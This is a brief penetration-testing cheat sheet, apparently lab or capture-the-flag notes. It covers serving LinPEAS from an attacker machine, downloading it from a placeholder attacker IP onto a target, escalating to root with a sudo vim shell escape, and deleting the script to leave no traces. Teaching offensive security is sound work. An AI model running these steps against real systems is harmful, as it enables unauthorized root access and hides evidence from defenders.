# Linux Privilege Escalation Enumeration: LinPEAS

* **What is LinPEAS?** `linpeas.sh` (Linux Privilege Escalation Awesome Script) is an automated enumeration tool. It does not exploit the system itself; instead, it scans the Linux target and highlights potential privilege escalation paths in **Red/Yellow**.
* **When to use (Use Case):** Run `linpeas.sh` immediately after getting a low-privileged user shell (`lucky`, `www-data`, etc.) to find misconfigured `sudo` rules, SUID binaries, cron jobs, capabilities, or credentials.

---

### Step 1: Host LinPEAS on Attacker Machine (Kali)
* **Use Case:** Start a temporary Python HTTP server in the directory containing `linpeas.sh` so the target machine can download it. *(Note: `-d` requires a folder path, not a file path).*

```bash
python3 -m http.server 8000 -d /usr/share/peass/linpeas
```

---

### Step 2: Transfer and Run LinPEAS on Target Machine

* **Download `linpeas.sh` into a writable directory (`/tmp`):**
```bash
wget http://<ATTACKER_IP>:8000/linpeas.sh -O /tmp/linpeas.sh
```

* **Give execute permission to the script:**
```bash
chmod +x /tmp/linpeas.sh
```

* **Run the LinPEAS scan:**
```bash
/tmp/linpeas.sh
```

* *(Optional) Run LinPEAS and save the output to a file for later reading:*
```bash
/tmp/linpeas.sh | tee /tmp/linpeas_out.txt
```

---

### Step 3: Analyze the Output (Signal vs. Noise)
* **Red Text + Yellow Background (High-confidence vector):** Highest priority findings (e.g., `(ALL : ALL) NOPASSWD: /usr/bin/vim`). Check these first.
* **Red Text:** Strong probability vectors (unusual SUID binaries, writable scripts, or exposed passwords/SSH keys).
* **Filtering False Positives:** Not every Red/Yellow line leads to a direct root shell. Ignore standard system defaults (like `/usr/bin/dumpcap` with `cap_net_raw`) and focus on custom misconfigurations (`sudo` rules, custom SUID binaries, or `cap_setuid`).

---

### Step 4: Exploit Using GTFOBins & Clean Up

* **Check `sudo` privileges manually (verification):**
```bash
sudo -l
```

* **Exploit the binary using GTFOBins (`Sudo` method example for `vim`):**
```bash
sudo /usr/bin/vim -c ':!/bin/bash'
```

* **Verify root access:**
```bash
id
```

* **Cleanup (After Getting Root):** Remove temporary enumeration files from `/tmp` so no traces are left behind:
```bash
rm -f /tmp/linpeas.sh
```
